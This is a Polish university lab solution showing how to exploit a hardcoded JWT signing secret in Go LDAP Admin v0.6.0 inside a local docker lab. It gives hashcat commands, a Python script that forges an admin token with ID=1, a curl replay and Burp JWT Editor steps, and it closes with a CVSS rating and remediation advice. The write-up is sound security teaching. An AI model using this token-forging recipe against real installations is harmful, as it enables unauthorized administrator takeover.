# Powtórzenie praktyczne (lab10) — rozwiązania

Wybrane zadania z poprzednich labów (lista powtórzeniowa):
JWT 3.11 · Path Traversal 1.6/1.8 · RCE 5.4 · SSRF 2.4 · XFF 8.6/8.7 ·
Metasploit 4.8 · XSS 8.7 · CSRF 6.5/6.6.

---

# JWT 3.11 — Go LDAP Admin: hardcoded JWT secret (CWE-798)

> **Cel:** wykorzystać zaszyty na stałe (i słaby) sekret podpisujący JWT w
> Go LDAP Admin v0.6.0 — złamać sekret, sforgować token administratora
> (`ID=1`) i uzyskać dostęp do API admina.

| | |
|---|---|
| **Aplikacja** | Go LDAP Admin (`docker-compose-cwe-798-ex1.yaml`) → `http://127.0.0.1:8888` |
| **Logowanie** | `admin` / `123456` |
| **Podatność** | CWE-798 — hardcoded JWT signing secret |
| **Sekret** | **`secret key`** (z `/app/config.yml`) |
| **Błąd logiki** | JWT weryfikuje tylko `ID` usera; admin ma `ID=1` → wystarczy sforgować token z `ID=1` |

## a) Uruchomienie
```bash
cd ~/Desktop/cyberbezpieczenstwo/lab10_2026-12-14
sudo docker compose -f docker-compose-cwe-798-ex1.yaml up -d
```
Stack: `go-ldap-admin` + `openldap`. UI na `:8888` (interfejs po chińsku —
pomaga tłumaczenie Chrome). Dane LDAP w `./data/` (w `.gitignore`).

## b–e) Przechwycenie JWT
Po zalogowaniu (admin/123456) każde żądanie do `/api/...` niesie nagłówek
`Authorization: Bearer eyJ...`. Token złapany w Burp (HTTP history →
`GET /api/user/info` → nagłówek Authorization).

Payload tokenu (base64url-decode drugiej części):
```json
{"exp":1840448131,"identity":1,"orig_iat":1797248131,
 "user":"{\"ID\":1,...,\"username\":\"admin\",...}"}
```
Autoryzacja opiera się o `identity`/`user.ID` — admin to `ID=1`.

## f) Złamanie sekretu — Hashcat (tryb 16500)
```bash
echo "<caly_jwt>" > jwt.txt
hashcat -m 16500 -a 0 jwt.txt rockyou.txt
```
rockyou **nie trafił** (14 mln haseł, Exhausted) — bo to nie typowe hasło, lecz
stały klucz aplikacji ze spacją. Sekret odczytany wprost z zaszytej konfiguracji
(to jest istota CWE-798):
```bash
sudo docker exec go-ldap-admin sh -c 'grep -iE "jwt|key" /app/config.yml'
#   jwt:
#     key: secret key      <-- hardcoded signing secret
```
Weryfikacja Hashcatem z celnym słownikiem (1 wyraz):
```bash
printf 'secret key\n' > secret.lst
hashcat -m 16500 -a 0 jwt.txt secret.lst
# Status: Cracked  ->  ...:secret key
```

## g) Forging tokenu admina
Mając sekret, forguję świeży JWT z `identity=1` / `user={"ID":1}`
(payload wg wzoru z PDF). Czystym HMAC-SHA256, bez zależności:
```python
import hmac, hashlib, base64, json
b64u = lambda b: base64.urlsafe_b64encode(b).rstrip(b'=')
secret  = b"secret key"
header  = {"alg":"HS256","typ":"JWT"}
payload = {"exp":1840448131,"identity":1,"orig_iat":1797248131,"user":json.dumps({"ID":1})}
h = b64u(json.dumps(header,separators=(',',':')).encode())
p = b64u(json.dumps(payload,separators=(',',':')).encode())
s = b64u(hmac.new(secret, h+b'.'+p, hashlib.sha256).digest())
print((h+b'.'+p+b'.'+s).decode())
```
(To samo robi `jwt.io` albo `cwe-798-forge` z PDF — sekret `secret key`.)

## h) Dostęp do API admina sforgowanym tokenem
```bash
FORGED="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...."   # token z kroku g
curl -s -o /dev/null -w "HTTP %{http_code}\n" -H "Authorization: Bearer $FORGED" \
  "http://127.0.0.1:8888/api/log/operation/list?username=&ip=&path=&status=&pageNum=1&pageSize=10"
```
Wynik:
```
HTTP 200    # z sforgowanym tokenem -> pelen dostep (zwraca logi operacji admina)
HTTP 401    # bez tokenu
```
![Sforgowany JWT → dostęp do /api/log/operation/list (200)](screeny/jwt_forged_200.png)

## i) Ocena krytyczności (CVSS 3.1 — propozycja)
Zaszyty, powszechnie znany sekret pozwala **bez znajomości hasła** sforgować
token administratora → pełne przejęcie konta admina (poufność/integralność/
dostępność):
```
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H  => 9.8 (Critical)
```
(jeśli przyjąć, że atakujący potrzebuje najpierw konta o niskich uprawnieniach:
`PR:L` → 8.8 High). Do weryfikacji na kalkulatorze NVD.

## Wariant alternatywny — forging w Burpie (rozszerzenie JWT Editor) 📝
Burp **nie łamie** HS256 (brak crackera — sekret bierzemy z hashcata/configu),
ale **edycję payloadu + podpisanie + replay** robi w całości:
1. Extensions → BApp Store → **JWT Editor** (działa też w Community).
2. JWT Editor → Keys → New **Symmetric Key**, pole `k` = base64url sekretu:
   `secret key` → `k = c2VjcmV0IGtleQ` → `{"kty":"oct","k":"c2VjcmV0IGtleQ"}`.
3. Żądanie do endpointu admina → **Send to Repeater**; w zakładce
   **„JSON Web Token"** ustaw `identity=1`, `user={"ID":1}`.
4. **Sign** → wybierz klucz symetryczny (`secret key`) → token przeliczony.
5. **Send** → `200` (logi admina); bez `Authorization` → `401`.

Przy realnej eskalacji wejściowym tokenem jest token **studenta** (niski priv),
w którym zmieniamy `ID`/`identity` na `1` i podpisujemy własnym kluczem.

## Na czym polega błąd
Klucz podpisujący JWT jest **zaszyty na stałe** w obrazie (`secret key`) i
wspólny dla wszystkich instalacji — każdy, kto go zna (odczyta z configu lub
złamie), może podpisać dowolny token. Dodatkowo aplikacja ufa `ID` z payloadu,
a admin ma stałe `ID=1` → trywialna eskalacja uprawnień.

## Jak naprawić
- **Losowy, unikalny sekret** per instalacja (zmienna środowiskowa/sekret
  menedżer), nigdy w kodzie/obrazie.
- Długi, wysokoentropijny klucz HS256 (lub podpis asymetryczny RS256).
- Nie opierać autoryzacji wyłącznie o pole z payloadu (`ID`); weryfikować rolę
  po stronie serwera względem bazy.
